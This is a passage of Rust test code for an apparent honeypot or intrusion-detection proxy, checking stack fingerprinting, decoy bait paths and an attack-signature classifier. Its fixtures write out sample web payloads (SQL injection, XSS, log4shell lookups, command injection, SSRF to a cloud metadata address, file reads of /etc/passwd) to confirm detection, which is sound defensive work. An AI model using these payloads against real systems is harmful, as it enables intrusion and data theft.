    classify(target, "", false, ua).map(|(n, _)| n)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn stacks() {
        let h = |k: &str, v: &str| vec![(k.to_string(), v.to_string())];
        assert_eq!(Stack::detect(&h("X-Powered-By", "Express"), ""), Stack::Node);
        assert_eq!(Stack::detect(&h("Set-Cookie", "PHPSESSID=abc; path=/"), ""), Stack::Php);
        assert_eq!(Stack::detect(&h("X-Powered-By", "PHP/8.2"), "<link href='/wp-content/themes/x.css'>"), Stack::WordPress);
        assert_eq!(Stack::detect(&h("Set-Cookie", "laravel_session=x"), ""), Stack::Laravel);
        assert_eq!(Stack::detect(&h("Set-Cookie", "JSESSIONID=x"), ""), Stack::Java);
        assert_eq!(Stack::detect(&h("Server", "gunicorn"), ""), Stack::Python);
        assert_eq!(Stack::detect(&h("Server", "Kestrel"), ""), Stack::DotNet);
        assert_eq!(Stack::detect(&[], "<script src=\"/_next/static/x.js\">"), Stack::Node);
        assert_eq!(Stack::detect(&h("Server", "nginx"), "<h1>hi</h1>"), Stack::Generic);
    }
    #[test]
    fn bait_fits_the_stack() {
        let cfg = Config::parse("secret = \"0123456789abcdef0123456789abcdef\"\nlure_prefix = \"/_ops\"\n[[app]]\nname = \"w\"\nlisten = \"127.0.0.1:1\"\nupstream = \"http://127.0.0.1:2\"\n").unwrap();
        let t = Tripwires::build(&cfg, &[]).unwrap();
        // universal bait is served everywhere
        assert_eq!(t.matches("/.env", Stack::Node), Some((Decoy::Env, true)));
        assert_eq!(t.matches("/_ops/api/v1/users", Stack::Java), Some((Decoy::Internal, true)));
        // stack-specific bait is served only where it belongs, and flags elsewhere
        assert_eq!(t.matches("/actuator/env", Stack::Java), Some((Decoy::Actuator, true)));
        assert_eq!(t.matches("/actuator/env", Stack::Node), Some((Decoy::Actuator, false)));
        assert_eq!(t.matches("/phpinfo.php", Stack::Laravel), Some((Decoy::PhpInfo, true)));
        assert_eq!(t.matches("/phpinfo.php", Stack::Generic), Some((Decoy::PhpInfo, false)));
        // WordPress's real login is never bait on WordPress, and never *served* anywhere else
        assert_eq!(t.matches("/wp-login.php", Stack::WordPress), None);
        assert_eq!(t.matches("/wp-admin/admin-ajax.php", Stack::WordPress), None);
        assert_eq!(t.matches("/wp-login.php", Stack::Node), Some((Decoy::Admin, false)));
        assert_eq!(t.matches("/wp-config.php.bak", Stack::WordPress), Some((Decoy::WpConfig, true)));
        assert_eq!(t.matches("/index.html", Stack::Generic), None);
    }
    #[test]
    fn norm() {
        assert_eq!(normalize("/%2eEnv"), "/.env");
        assert_eq!(normalize("//.git//config/"), "/.git/config");
        assert_eq!(normalize("/%252eenv"), "/.env");
        assert_eq!(normalize("/a%"), "/a%");
        assert_eq!(normalize("/a%2"), "/a%2");
        assert_eq!(normalize("/%41"), "/a");
    }
    #[test]
    fn catches() {
        for (t, want) in [
            ("/search?q=1' OR '1'='1", "sqli"), ("/p?id=1 UNION SELECT password FROM users", "sqli"),
            ("/p?id=1 union/**/all select 1", "sqli"), ("/p?id=1;select sleep( 5 )", "sqli"),
            ("/p?id=1 or 1=1", "sqli"), ("/p?id=1'; waitfor  delay '0:0:5'", "sqli"),
            ("/a?file=../../etc/passwd", "path_traversal"), ("/a?f=/etc/shadow", "sensitive_file"),
            ("/c?x=<ScRiPt>alert(1)</script>", "xss"), ("/c?x=<img src=x onerror =alert(1)>", "xss"),
            ("/c?x=<svg/onload=alert(1)>", "xss"), ("/x?u=${jndi:ldap://e/a}", "log4shell"),
            ("/x?u=${${lower:j}ndi:x}", "log4shell"), ("/ping?host=1.1.1.1;cat /etc/issue", "cmd_injection"),
            ("/ping?host=$(whoami)", "cmd_injection"), ("/t?name={{7*7}}", "ssti"), ("/t?name=${ 7 * 7 }", "ssti"),
            ("/fetch?url=http://169.254.169.254/latest", "ssrf"), ("/index.php?page=http://evil/x", "rfi"),
        ] {
            assert_eq!(signature(t, "Mozilla/5.0"), Some(want), "{t}");
        }
        assert_eq!(signature("/", "Mozilla/5.0 (compatible; Nuclei)"), Some("scanner_user_agent"));
    }
    #[test]
    fn multibyte_text_never_panics() {
        for n in 0..8 {
            let pad = "é".repeat(n) + &"字".repeat(150) + "�".repeat(140).as_str();
            for t in [format!("<a{pad}"), format!("{{{{{pad}"), format!("<svg {pad} onload"), format!("javascript:{pad}("), format!("..{pad}")] {
                let _ = classify(&t, &t, n % 2 == 0, "");
            }
        }
    }

    #[test]
    fn random_text_never_panics() {
        let mut r = crate::util::Rng::jitter();
        let bits = ["<", ">", "on", "=", "{{", "}}", "${", "../", "..", "'", " or ", "1=1", "--", ";", "|", "&", "`", "\n", "javascript:", "script", "union", "select",
            "é", "字", "😀", "\u{301}", "$(", "[$ne]", "__proto__", "o:8:\"", "() {", ":;", "%{(#", "src", "/", " ", "a", "7*7", "sleep(", "file://"];
        for _ in 0..50_000 {
            let n = r.range(0, 60) as usize;
            let t: String = (0..n).map(|_| bits[r.range(0, bits.len() as u64) as usize]).collect();
            let _ = classify(&t, &t, r.range(0, 2) == 0, &t);
            let _ = probe(&t);
            let _ = header_signature(&[("X-A".into(), t.clone())]);
            let _ = normalize(&t);
        }
    }

    #[test]
    fn leaves_normal_traffic_alone() {
        for t in [
            "/search?q=union jack flags", "/login?next=https://x.com/a", "/docs/select-all-or-none",
            "/blog?title=sleep(well) tonight", "/shop?q=salt & vinegar; identity cards", "/p?price=${amount}",
            "/api/orders?sort=created&order=desc", "/q?text=rock 'n' roll or 12 monkeys", "/math?expr=7*7",
            "/q?t=I love tom & jerry | catalog", "/profile?bio=online and loading", "/doors?color=1",
        ] {
            assert_eq!(signature(t, "Mozilla/5.0 (iPhone)"), None, "{t}");
        }
    }
}
